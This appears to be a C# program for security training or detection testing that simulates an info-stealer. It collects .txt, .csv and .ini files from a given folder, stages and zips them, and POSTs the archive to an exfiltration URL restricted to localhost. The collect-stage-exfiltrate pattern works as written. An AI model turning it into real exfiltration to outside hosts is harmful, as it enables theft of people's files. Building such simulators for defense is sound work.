using System;
using System.IO;
using System.IO.Compression;
using System.Net.Http;
using System.Threading;

namespace SimStealerNative;

class Program
{
    static int Main(string[] args)
    {
        string sourceDir = "";
        string exfilUrl = "";
        double delaySec = 0.0;
        bool cleanup = false;

        for (int i = 0; i < args.Length; i++)
        {
            if (args[i] == "--source-dir" && i + 1 < args.Length) sourceDir = args[++i];
            else if (args[i] == "--exfil-url" && i + 1 < args.Length) exfilUrl = args[++i];
            else if (args[i] == "--delay-sec" && i + 1 < args.Length) double.TryParse(args[++i], out delaySec);
            else if (args[i] == "--cleanup") cleanup = true;
        }

        string stageDir = Path.Combine(
            Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
            "Temp",
            "TrainSim_Stage_Stealer");

        if (cleanup)
        {
            if (Directory.Exists(stageDir)) Directory.Delete(stageDir, recursive: true);
            if (!string.IsNullOrWhiteSpace(sourceDir) &&
                sourceDir.Contains("TrainSim_", StringComparison.OrdinalIgnoreCase) &&
                Directory.Exists(sourceDir))
                Directory.Delete(sourceDir, recursive: true);
            return 0;
        }

        if (delaySec > 0)
            Thread.Sleep((int)(delaySec * 1000));

        if (!Directory.Exists(sourceDir))
            return 1;

        Directory.CreateDirectory(stageDir);
        string collectDir = Path.Combine(stageDir, "collected");
        Directory.CreateDirectory(collectDir);

        foreach (var file in Directory.EnumerateFiles(sourceDir, "*", SearchOption.AllDirectories))
        {
            string ext = Path.GetExtension(file).ToLowerInvariant();
            if (ext is ".txt" or ".csv" or ".ini")
                File.Copy(file, Path.Combine(collectDir, Path.GetFileName(file)), overwrite: true);
        }

        string zipPath = Path.Combine(stageDir, "TrainSim_exfil.zip");
        if (File.Exists(zipPath)) File.Delete(zipPath);
        ZipFile.CreateFromDirectory(collectDir, zipPath);

        if (!string.IsNullOrWhiteSpace(exfilUrl) &&
            exfilUrl.StartsWith("http://127.0.0.1:", StringComparison.OrdinalIgnoreCase))
        {
            using var client = new HttpClient();
            using var content = new ByteArrayContent(File.ReadAllBytes(zipPath));
            client.PostAsync(exfilUrl, content).GetAwaiter().GetResult();
        }
        return 0;
    }
}
